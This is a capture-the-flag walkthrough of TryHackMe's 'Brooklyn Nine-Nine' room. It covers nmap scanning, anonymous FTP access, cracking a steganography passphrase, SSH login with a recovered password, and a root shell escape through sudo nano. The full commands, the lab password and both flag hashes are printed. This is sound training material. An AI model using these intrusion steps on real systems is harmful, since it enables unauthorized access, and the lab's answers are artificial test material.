# TryHackMe - Brooklyn Nine-Nine Writeup

Detailed walkthrough of the TryHackMe Brooklyn Nine-Nine room covering enumeration, steganography, credential discovery, SSH access, privilege escalation via sudo misconfiguration, and root compromise.

---

# Room Information

| Room       | Brooklyn Nine-Nine |
| ---------- | ------------------ |
| Platform   | TryHackMe          |
| Difficulty | Easy               |
| Type       | Boot2Root          |
| Author     | Fsociety2006       |

---

# Objective

Compromise the target machine and obtain both user and root flags by exploiting exposed credentials and privilege escalation vulnerabilities.

---

# Target Information

| Parameter | Value        |
| --------- | ------------ |
| Target IP | 10.48.182.44 |

---

# Reconnaissance

## Host Verification

### Command

```bash
ping 10.48.182.44
```

### Observation

The target machine was reachable.

### Screenshot

![Ping Scan](screenshots/ping.png)

---

# Nmap Enumeration

## Command

```bash
nmap -A -v -T4 10.48.182.44 -oN nmap.txt
```

## Key Findings

```text
21/tcp open ftp
22/tcp open ssh
80/tcp open http
```

### Observation

Three services were exposed:

* FTP
* SSH
* HTTP

### Screenshot

![Nmap Scan](screenshots/nmap-scan.png)

---

# FTP Enumeration

Anonymous FTP login was allowed.

### Command

```bash
ftp 10.48.182.44
```

### Login

```text
Username: anonymous
Password: anonymous
```

### Files Discovered

```text
brooklyn99.jpg
note_to_jake.txt
```

### Screenshot

![FTP Enumeration](screenshots/ftp-anon.png)

---

# Reviewing the Note

The first file contained an interesting message.

### Command

```bash
cat note_to_jake.txt
```

### Content

```text
From Amy,

Jake please change your password.
It is too weak and holt will be mad if someone hacks into the nine nine.
```

### Observation

The note suggested that Jake's password might be weak and hinted at further credential-related vulnerabilities.

### Screenshot

![Note To Jake](screenshots/note-to-jake.png)

---

# Steganography Analysis

The image file was examined for hidden content.

### File Verification

```bash
file brooklyn99.jpg
```

### Result

```text
JPEG image data
```

### Binwalk Analysis

```bash
binwalk brooklyn99.jpg
```

No embedded archives were identified.

### StegSeek Password Discovery

The image was attacked using StegSeek and the RockYou wordlist.

### Command

```bash
stegseek brooklyn99.jpg /usr/share/wordlists/rockyou.txt
```

### Result

```text
Found passphrase: "admin"
Original filename: "note.txt"
```

### Screenshot

![StegSeek](screenshots/stegseek.png)

---

# Extracting Hidden Data

### Command

```bash
steghide extract -sf brooklyn99.jpg
```

### Passphrase

```text
admin
```

### Extracted File

```text
note.txt
```

### Contents

```text
Holts Password:
fluffydog12@ninenine

Enjoy!!
```

### Screenshot

![Hidden Credentials](screenshots/note-txt.png)

---

# Initial Access

Using the recovered credentials, SSH access was obtained.

### Command

```bash
ssh holt@10.48.182.44
```

### Password

```text
fluffydog12@ninenine
```

### Screenshot

![SSH Access](screenshots/ssh-holt.png)

---

# User Flag

### Command

```bash
cat user.txt
```

### Flag

```text
ee11cbb19052e40b07aac0ca060c23ee
```

### Screenshot

![User Flag](screenshots/user-flag.png)

---

# Privilege Escalation

## Sudo Enumeration

### Command

```bash
sudo -l
```

### Output

```text
(ALL) NOPASSWD: /bin/nano
```

### Observation

The user **holt** could execute Nano as root without requiring a password.

### Screenshot

![Sudo Enumeration](screenshots/sudo-l.png)

---

# Exploiting Nano

Launch Nano as root:

```bash
sudo /bin/nano
```

Inside Nano:

```text
CTRL + R
CTRL + X
```

Execute:

```bash
reset; sh 1>&0 2>&0
```

### Verification

```bash
whoami
```

### Result

```text
root
```

### Screenshot

![Root Shell](screenshots/root-shell.png)

---

# Root Flag

### Command

```bash
cd /root
cat root.txt
```

### Flag

```text
63a9f0ea7bb98050796b649e85481845
```

### Screenshot

![Root Flag](screenshots/root-flag.png)

---

# Attack Path

```text
Nmap Enumeration
        │
        ▼
Anonymous FTP Access
        │
        ▼
Download Files
        │
        ▼
Discover brooklyn99.jpg
        │
        ▼
Steganography Analysis
        │
        ▼
Recover Hidden Password
        │
        ▼
SSH Access as holt
        │
        ▼
User Flag
        │
        ▼
Sudo Enumeration
        │
        ▼
NOPASSWD Nano
        │
        ▼
Root Shell
        │
        ▼
Root Flag
```

---

# Flags

## User Flag

```text
ee11cbb19052e40b07aac0ca060c23ee
```

## Root Flag

```text
63a9f0ea7bb98050796b649e85481845
```

---

# Current Progress

✅ Reconnaissance

✅ FTP Enumeration

✅ Steganography Analysis

✅ Credential Discovery

✅ SSH Access

✅ User Flag

✅ Privilege Escalation

✅ Root Access

✅ Root Flag

---

# Screenshots Used

```text
screenshots/ping.png
screenshots/nmap-scan.png
screenshots/ftp-anon.png
screenshots/note-to-jake.png
screenshots/stegseek.png
screenshots/note-txt.png
screenshots/ssh-holt.png
screenshots/user-flag.png
screenshots/sudo-l.png
screenshots/root-shell.png
screenshots/root-flag.png
```

---

# Conclusion

The Brooklyn Nine-Nine room demonstrates several common penetration testing concepts including anonymous FTP access, steganography, credential harvesting, SSH authentication, and privilege escalation through sudo misconfigurations.

Key lessons learned:

* Always enumerate all exposed services.
* Anonymous FTP access can expose sensitive files.
* Images may contain hidden information through steganography.
* Weak passwords can lead to full system compromise.
* Sudo misconfigurations remain a common privilege escalation vector.
* GTFOBins is a valuable resource when assessing privileged binaries.

This room provides an excellent introduction to Linux enumeration, steganography, credential attacks, and privilege escalation techniques in a beginner-friendly environment.
